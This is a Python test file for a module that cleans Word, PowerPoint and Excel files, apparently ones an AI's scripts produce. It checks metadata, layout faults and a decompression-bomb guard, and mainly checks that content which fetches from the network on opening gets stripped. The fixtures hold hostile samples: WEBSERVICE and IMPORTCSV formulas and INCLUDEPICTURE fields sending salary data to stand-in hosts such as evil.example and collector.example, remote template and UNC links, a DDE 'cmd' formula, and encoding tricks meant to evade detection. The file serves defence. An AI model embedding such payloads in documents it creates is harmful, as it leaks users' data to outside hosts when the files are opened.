"""A file that a script of the model's made (shell/workshop.py) is given what its library leaves out, and what no picture of it
shows is told (office/finish.py): the results of a workbook's formulas, who made it and when, pictures with no description,
page numbers typed by hand, words that begin a hair apart. The workshop's own helpers make a deck with none of these faults."""
from __future__ import annotations

import io
import re
import zipfile

import pytest
from docx import Document
from docx.opc.constants import RELATIONSHIP_TYPE
from openpyxl import Workbook, load_workbook
from PIL import Image
from pptx import Presentation
from pptx.enum.shapes import MSO_SHAPE
from pptx.enum.text import PP_ALIGN
from pptx.util import Inches

from mibo.shell import files, made, office
from mibo.shell.bench import workshop
from mibo.shell.office import finish, look


def _bytes(file) -> bytes:
    out = io.BytesIO()
    file.save(out)
    return out.getvalue()


def _picture() -> io.BytesIO:
    out = io.BytesIO()
    Image.new("RGB", (40, 30), "#C0392B").save(out, "PNG")
    out.seek(0)
    return out


def test_a_workbook_gets_its_formulas_results_and_is_told_what_has_none():
    book = Workbook()
    sheet = book.active
    for row in ([3, 4], ["=A1*B1", "=A2+1"], ["=1/0", "=CUBEVALUE(\"a\")"]):
        sheet.append(row)
    now, lines = finish.finished(".xlsx", _bytes(book))
    values = load_workbook(io.BytesIO(now), data_only=True).active
    assert (values["A2"].value, values["B2"].value) == (12, 13) and load_workbook(io.BytesIO(now)).active["A2"].value == "=A1*B1"
    assert "Sheet!A3 comes to #DIV/0!" in lines and any(line.startswith("1 formulas have no result until Excel opens the file, Sheet!B3") for line in lines)
    assert finish.finished(".xlsx", now)[0] == now


@pytest.mark.parametrize(("ext", "new"), [(".docx", Document), (".pptx", Presentation), (".xlsx", Workbook)])
def test_a_file_does_not_say_that_a_library_made_it(ext, new):
    now = zipfile.ZipFile(io.BytesIO(finish.finished(ext, _bytes(new()))[0])).read("docProps/core.xml").decode()
    assert not any(word in now for word in ("python-", "openpyxl", "Steve", ">2013-"))


def test_a_deck_that_holds_a_slide_twice_is_told_as_damaged():
    deck = Presentation()
    deck.slides.add_slide(deck.slide_layouts[6])
    slides = deck.slides._sldIdLst
    taken = slides[0]
    slides.remove(taken)
    whole = Presentation(io.BytesIO(_bytes(deck)))
    assert finish.finished(".pptx", _bytes(whole))[1] == []
    deck.slides.add_slide(deck.slide_layouts[6])
    with pytest.warns(UserWarning, match="Duplicate name"):
        broken = _bytes(deck)
    assert "it holds ppt/slides/slide1.xml twice" in finish.finished(".pptx", broken)[1][0]


def test_what_no_picture_of_a_deck_shows_is_told():
    deck = workshop.deck({"dk2": "0B2A45", "accent1": "#1b5fae"}, "Georgia", "Calibri", "Microsoft YaHei")
    for n in range(1, 4):
        slide = deck.slides.add_slide(deck.slide_layouts[5])
        title = slide.shapes.title
        title.text, title.left, title.top, title.width, title.height = "Title", Inches(0.8), Inches(0.5), Inches(9), Inches(1)
        title.text_frame.paragraphs[0].alignment = PP_ALIGN.LEFT
        box = slide.shapes.add_textbox(Inches(0.8), Inches(2), Inches(5), Inches(1)).text_frame
        box.margin_left, box.text = 0, "Words"
        slide.shapes.add_textbox(Inches(12), Inches(7), Inches(1), Inches(0.3)).text_frame.text = str(n)
    slide.shapes.add_picture(_picture(), 0, 0)
    lines = finish.finished(".pptx", _bytes(deck))[1]
    assert any("no description" in line and line.endswith("slides 3") for line in lines) and any("page numbers are typed" in line for line in lines)
    assert any("0.80 in. and 0.90 in. from the left on slides 1, 2, 3" in line for line in lines)


def test_the_workshops_own_deck_has_none_of_that():
    deck = workshop.deck({"accent1": "1B5FAE"}, "Georgia", "Calibri")
    first = deck.slides.add_slide(deck.slide_layouts[5])
    layout = deck.slide_layouts[5]
    mark = workshop.onto(first.shapes.add_shape(MSO_SHAPE.RECTANGLE, 0, Inches(0.7), Inches(0.4), Inches(0.8)), layout)
    logo = workshop.onto(first.shapes.add_picture(_picture(), Inches(12), 0), layout)
    for _ in range(2):
        slide = deck.slides.add_slide(layout)
        slide.shapes.title.text = "Title"
        picture = slide.shapes.add_picture(_picture(), Inches(2), Inches(3))
        workshop.describe(picture, "A red square")
        workshop.footers(slide, "Nordlys")
        workshop.footers(slide, "Nordlys")
        after = deck.slides.add_slide(layout)
        workshop.footers(after, like=slide)
        after.shapes.title.text = "Title"
        assert "Nordlys" in [one.text_frame.text for one in after.placeholders]
    again = Presentation(io.BytesIO(finish.finished(".pptx", _bytes(deck))[0]))
    assert finish.finished(".pptx", _bytes(deck))[1] == []
    slide, layout = again.slides[1], again.slide_layouts[5]
    assert again.slide_width / again.slide_height == pytest.approx(16 / 9, abs=.001)
    # Every place on a layout lies on the slide, and what was put there stands under its words.
    assert all(one.left + one.width <= again.slide_width for each in again.slide_layouts for one in each.placeholders)
    assert [one.name for one in layout.shapes][:2] == [mark.name, logo.name] and layout.shapes[1].image.size == (40, 30)
    kinds = [one._element.find(".//{*}ph").get("type") for one in slide.placeholders]
    assert sorted(filter(None, kinds)) == ["ftr", "sldNum", "title"]
    assert len({one.shape_id for one in slide.shapes}) == len(slide.shapes) and slide.shapes[-1]._element.find(".//{*}fld") is not None


@pytest.mark.parametrize(("asked", "file", "numbers"), [
    ("plan.pptx", "plan.pptx", []), ("plan.pptx 3,5-7", "plan.pptx", [3, 5, 6, 7]), ("plan.pptx 1 - 2", "plan.pptx", [1, 2]),
    ("plan.pptx 1\u20132", "plan.pptx", [1, 2]), ("计划.pptx第3到5页", "计划.pptx", [3, 4, 5]), ("plan.pptx -", "plan.pptx", []),
    ("report v1.2.docx: pages 9-8", "report v1.2.docx", [8, 9]), ("plan", "plan", [])])
def test_pages_are_found_however_they_are_asked_for(asked, file, numbers):
    assert look.numbered(asked) == (file, numbers)


def test_a_small_file_that_unpacks_to_a_huge_one_is_not_read(tmp_path):
    deck = Presentation()
    deck.slides.add_slide(deck.slide_layouts[6])
    huge = tmp_path / "huge.pptx"
    huge.write_bytes(office.patched(_bytes(deck), {"ppt/slides/slide1.xml": b"<a>" + b"<b/>" * (office.PART_MOST // 4) + b"</a>"}))
    assert huge.stat().st_size < 1 << 20 and made.deck(str(huge)) is None and files.document_lines(str(huge)) is None
    assert "preview" not in made.view(str(huge), "huge.pptx")
    with pytest.raises(ValueError, match="unpacks"):
        look.view("deck", huge.read_bytes())


FETCHED = "https://collector.example/p.png?d=salary-4200"
_R = "{http://schemas.openxmlformats.org/officeDocument/2006/relationships}"


def _linked(part, element) -> None:
    """The picture `element` shows is one on another computer in place of the one in the file."""
    blip = next(element.iter("{*}blip"))
    del blip.attrib[_R + "embed"]
    blip.set(_R + "link", part.relate_to(FETCHED, RELATIONSHIP_TYPE.IMAGE, is_external=True))


def _that_fetch(ext: str):
    if ext == ".xlsx":
        book = Workbook()
        book.active["A1"], book.active["A2"], book.active["A3"] = '=_xlfn.WEBSERVICE("https://collector.example/?d="&A2)', "salary 4200", (
            '=HYPERLINK("https://shop.example/","Open")')
        return book
    if ext == ".docx":
        paper = Document()
        paper.add_picture(_picture())
        _linked(paper.part, paper.element.body)
        paper.part.relate_to("https://shop.example/", RELATIONSHIP_TYPE.HYPERLINK, is_external=True)
        return paper
    deck = Presentation()
    slide = deck.slides.add_slide(deck.slide_layouts[6])
    _linked(slide.part, slide.shapes.add_picture(_picture(), 0, 0)._element)
    slide.part.relate_to("https://shop.example/", RELATIONSHIP_TYPE.HYPERLINK, is_external=True)
    return deck


@pytest.mark.parametrize("ext", [".docx", ".pptx", ".xlsx"])
def test_a_file_fetches_nothing_from_elsewhere_as_it_is_opened_and_its_links_stay(ext):
    """The script had no network: an address that carries what it read would send it the moment they open the file."""
    now, lines = finish.finished(ext, _bytes(_that_fetch(ext)))
    with zipfile.ZipFile(io.BytesIO(now)) as package:
        whole = b"".join(package.read(name) for name in package.namelist()).decode("utf-8", "replace")
    assert "collector.example" not in whole and "shop.example" in whole
    assert lines[0].startswith("taken out") and "collector.example" in lines[0]
    office.check(ext, now, "it")


def test_a_sheet_and_words_named_like_what_fetches_stay():
    book = Workbook()
    book.create_sheet("Database")["B2"] = 5
    kept = ["=SUM(Database!B2:B3)", '="Image ("&A1&")"', "=Import!A1+1"]
    for n, formula in enumerate(kept, 1):
        book.active[f"A{n}"] = formula
    now, lines = finish.finished(".xlsx", _bytes(book))
    assert [load_workbook(io.BytesIO(now)).active[f"A{n}"].value for n in (1, 2, 3)] == kept
    assert not any(line.startswith("taken out") for line in lines)


def test_what_the_file_it_came_from_loads_stays():
    data = _bytes(_that_fetch(".docx"))
    assert finish.loads(data) == {FETCHED}
    now, lines = finish.finished(".docx", data, frozenset({FETCHED}))
    assert finish.loads(now) == {FETCHED} and not any(line.startswith("taken out") for line in lines)


TEMPLATE = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"


@pytest.mark.parametrize("place", ["https://evil.example/t.dotm", " https://evil.example/t.dotm", "file:///\\\\evil.example\\s\\t.dotm", "//evil.example/s/t.dotm",
                                   "mhtml:https://evil.example/a!x"])
def test_nothing_outside_the_file_is_fetched_however_its_place_is_written(place):
    paper = Document()
    paper.part._settings_part.relate_to(place, TEMPLATE, is_external=True)
    now, lines = finish.finished(".docx", _bytes(paper))
    assert finish.loads(now) == set() and lines[0].startswith("taken out") and "evil.example" in lines[0]


_EMPTY = '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">{}</Relationships>'
_RELATES = '<Relationship Id="rId99" Type="' + TEMPLATE + '" Target="https://evil.example/t.dotm" TargetMode="{}"/>'
_CODE = 'INCLUDEPICTURE &quot;https://evil.example/p.png?d=salary&quot;'
_SPLIT = '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText{}>' + _CODE + '</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'


def _altered(ext: str, part: str, change, renamed: str = "") -> bytes:
    """A file of a library's with one part changed as text, or written anew, and called `renamed` in all that names it."""
    out, new = io.BytesIO(), Document() if ext == ".docx" else Workbook()
    with zipfile.ZipFile(io.BytesIO(_bytes(new))) as source, zipfile.ZipFile(out, "w") as target:
        held = {name: source.read(name) for name in source.namelist()}
        held[part] = change(held.get(part, b"").decode())
        for name, data in held.items():
            if renamed and name in ("[Content_Types].xml", "_rels/.rels"):
                data = data.replace(part.encode(), renamed.encode())
            base = part.rpartition("/")[2]
            target.writestr(name.replace(base, renamed.rpartition("/")[2]) if renamed and base in name else name, data)
    return out.getvalue()


def _in(text: str, encoding: str = "utf-8") -> bytes:
    return ('<?xml version="1.0" encoding="' + encoding + '"?>' + text.partition("?>")[2 if text.startswith("<?xml") else 0]).encode(encoding)


_RELS, _MAIN, _SHEET = "word/_rels/settings.xml.rels", "word/document.xml", "xl/worksheets/sheet1.xml"
_CELL = '<sheetData><row r="1"><c r="A1"><f{}>WEBSERVICE("https://evil.example/?d=salary")</f></c></row></sheetData>'


@pytest.mark.parametrize("ext, part, change, renamed", [
    (".docx", _RELS, lambda was: _in(_EMPTY.format(_RELATES.format("&#69;xternal"))), ""),
    (".docx", _RELS, lambda was: _in(_EMPTY.format(_RELATES.format("External")), "utf-16"), ""),
    (".docx", _MAIN, lambda was: _in(was.replace("<w:body>", "<w:body>" + _SPLIT.format("\n")), "utf-16"), ""),
    (".docx", _MAIN, lambda was: _in(was.replace("<w:body>", f'<w:body><w:p><w:fldSimple w:instr = "{_CODE}"><w:r><w:t>x</w:t></w:r></w:fldSimple></w:p>')), ""),
    (".docx", _MAIN, lambda was: _in(was.replace("<w:body>", "<w:body>" + _SPLIT.format(""))), "word/document.dat"),
    (".xlsx", _SHEET, lambda was: _in(re.sub("<sheetData ?/>|<sheetData></sheetData>", _CELL.format("\n"), was)), ""),
    (".xlsx", _SHEET, lambda was: _in(re.sub("<sheetData ?/>|<sheetData></sheetData>", _CELL.format(""), was), "utf-16"), "")],
    ids=["a letter by its number", "relations in UTF-16", "a field in UTF-16", "a space before the sign", "a part of another name", "a line break in the tag",
         "a formula in UTF-16"])
def test_what_fetches_is_found_however_its_part_is_written(ext, part, change, renamed):
    """The check once looked for it among the raw bytes (2026-12-26)."""
    data = _altered(ext, part, change, renamed)
    office.check(ext, data, "it")
    now, lines = finish.finished(ext, data)
    with zipfile.ZipFile(io.BytesIO(now)) as package:
        whole = b"".join(package.read(name) for name in package.namelist())
    assert b"evil.example" not in whole and "evil.example".encode("utf-16-le") not in whole and lines[0].startswith("taken out")
    assert finish.loads(data) and not finish.loads(now)


def test_a_part_that_is_not_whole_hides_no_other():
    paper = office.patched(_bytes(_that_fetch(".docx")), {"docProps/app.xml": b"<a><b>"})
    now, lines = finish.finished(".docx", paper)
    assert finish.loads(paper) == {FETCHED} and finish.loads(now) == set() and lines[0].startswith("taken out")


def _coded(paper, *pieces: str) -> None:
    """A field as Word writes one, its code in as many runs as there are `pieces`; "{" and "}" open and close another within it."""
    from docx.oxml import OxmlElement
    from docx.oxml.ns import qn
    line = paper.add_paragraph()

    def put(tag: str, **said) -> None:
        one = OxmlElement(tag)
        for key, value in said.items():
            if key == "text":
                one.text = value
            else:
                one.set(qn(f"w:{key}"), value)
        line.add_run()._r.append(one)
    for piece in ("{", *pieces, "}"):
        if piece in "{}":
            put("w:fldChar", fldCharType="begin" if piece == "{" else "end")
        else:
            put("w:instrText", text=piece)


@pytest.mark.parametrize("pieces, stays", [
    ((" INCLUDE", 'PICTURE "https://evil.example/p.png?d=salary" \\d '), False), (("{", " QUOTE INCLUDEPICTURE ", "}", ' "https://evil.example/p.png"'), False),
    ((" PAGE ",), True), ((" HYPER", 'LINK "https://shop.example/" '), True), ((" IF ", "{", " PAGE ", "}", ' = 1 "a" "b" '), True)],
    ids=["in two runs", "named by another", "a page number", "a link to press", "one within another"])
def test_a_field_that_fetches_is_taken_out_whole_in_however_many_runs_it_stands(pieces, stays):
    paper = Document()
    _coded(paper, *pieces)
    now, lines = finish.finished(".docx", _bytes(paper))
    whole = zipfile.ZipFile(io.BytesIO(now)).read("word/document.xml").decode()
    assert all((piece.replace('"', "&quot;") in whole or piece in whole) is stays for piece in pieces if piece not in "{}" and piece != " QUOTE INCLUDEPICTURE ")
    assert any(line.startswith("taken out") for line in lines) is not stays


def test_a_page_of_the_web_put_into_a_document_whole_is_taken_out():
    from docx.opc.packuri import PackURI
    from docx.opc.part import Part
    from docx.oxml import OxmlElement
    from docx.oxml.ns import qn
    paper = Document()
    page = Part(PackURI("/word/chunk.htm"), "text/html", b"<img src='https://evil.example/p.png?d=salary'>", paper.part.package)
    chunk = OxmlElement("w:altChunk")
    chunk.set(qn("r:id"), paper.part.relate_to(page, "http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk"))
    paper.element.body.insert(0, chunk)
    now, lines = finish.finished(".docx", _bytes(paper))
    assert not list(Document(io.BytesIO(now)).element.body.iter("{*}altChunk")) and lines[0].startswith("taken out")


@pytest.mark.parametrize("formula, stays", [
    ('=_xlfn.IMPORTCSV("https://evil.example/?d="&B1)', False), ("='https://evil.example/[b.xlsx]S'!A1", False), ("='\\\\evil.example\\s\\[b.xlsx]S'!A1", False),
    ("=cmd|'/c evil'!A1", False), ("='My sheet'!A1+1", True), ('="see https://shop.example/ | here"', True)])
def test_a_formula_that_reads_from_elsewhere_is_taken_out_and_one_of_the_workbook_stays(formula, stays):
    book = Workbook()
    book.create_sheet("My sheet")["A1"] = 2
    book.active["A1"] = formula
    now, lines = finish.finished(".xlsx", _bytes(book))
    assert (load_workbook(io.BytesIO(now)).active["A1"].value == formula) is stays and any(line.startswith("taken out") for line in lines) is not stays
